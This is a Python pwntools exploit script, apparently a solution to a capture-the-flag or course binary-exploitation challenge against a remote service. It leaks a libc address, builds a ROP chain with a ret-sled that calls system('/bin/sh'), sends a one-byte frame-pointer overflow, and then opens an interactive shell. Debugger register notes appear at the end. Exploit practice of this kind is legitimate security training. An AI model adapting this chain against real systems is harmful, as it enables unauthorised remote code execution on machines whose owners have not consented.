#!/usr/bin/python3
from pwn import *

context.arch = 'amd64'
host = "6447.lol"
port = 9002
local = './bsl'

context.log_level = 'info'
elf = ELF(local, checksec=False)
context.binary = elf
# context.log_level = "DEBUG"
context(terminal=['tmux', 'split-window', '-h'])

local_libc = "/lib/x86_64-linux-gnu/libc.so.6"
remote_libc = "libc6_2.39-0ubuntu8.6_amd64.so"

if args.REMOTE:
	libc = ELF(remote_libc)
	p = remote(host, port)  
	rop = ROP(remote_libc)
	# 0x000000000008a520: add rsp, 0x2c8; pop rbx; pop r12; pop r13; pop rbp; ret; 
	PIVOT_OFFSET = 0x8a520
else:
	libc = elf.libc
	p = elf.process()
	rop = ROP(libc)
	# 0x0000000000083267: add rsp, 0x2c0; pop rbp; pop r12; pop r13; ret;
	PIVOT_OFFSET = 0x83267

# pause()
p.sendline(b'y')

p.recvuntil(b'favourite is: ')
ext = p.recvuntil(b'\n', drop=True).strip()
print(ext)
puts_addr = int(ext, 16)
libc.address = puts_addr - libc.symbols['puts']

p.sendline(b'y')
p.sendline(b'0')

# buffer from main of rbp-0x1930 size
# reads 0x192e bytes in

# 1 payload
# rop_chain = b'B' * 0x1850
pop_rdi = libc.address + rop.find_gadget(["pop rdi", "ret"]).address
rop_chain = p64(pop_rdi)
rop_chain += p64(next(libc.search(b"/bin/sh")))
rop_chain += p64(libc.symbols["system"])
rop_chain_length = len(rop_chain)

payload = p64(libc.address + rop.find_gadget(["ret"]).address) * ((0x192c - rop_chain_length) // 8)
payload += rop_chain
# print(len(rop_chain))

# rop_chain = p64(libc.address + rop.find_gadget(["ret"]).address)
# rop_chain += b'B' * (0x192c - 8)
# p.sendlineafter(b'interesting number fact!', rop_chain)
p.sendlineafter(b'interesting number fact!', payload)

p.sendline(b'y')
p.recvuntil(b'Mine is: ')
ext = p.recvuntil(b'\n', drop=True).strip()
print(ext)
# pie leaked
get_number_addr = int(ext, 16) # maybe useful to restore main_continue? 

p.sendline(b'1')

payload = b'A' * 0xd1
# allow one byte of change to overflow rbp of 1 byte
# payload += p64(libc.address + rop.find_gadget(["add rsp, 8", "ret"]).address)
print(payload)
# pause()
p.sendlineafter(b'Why not?\n', payload)

p.interactive()

'''
# before overflow fgets
rip            0x64a80e3442de      0x64a80e3442de <least_fav+113>
rbp            0x7fffad2173a0      0x7fffad2173a0
rsp            0x7fffad2172d0      0x7fffad2172d0


# after overflow fgets
rip            0x64a80e3442e6      0x64a80e3442e6 <least_fav+121>
rbp            0x7fffad2173a0      0x7fffad2173a0
rsp            0x7fffad2172d0      0x7fffad2172d0

0x7fffad2173b0: start of main's buffer
'''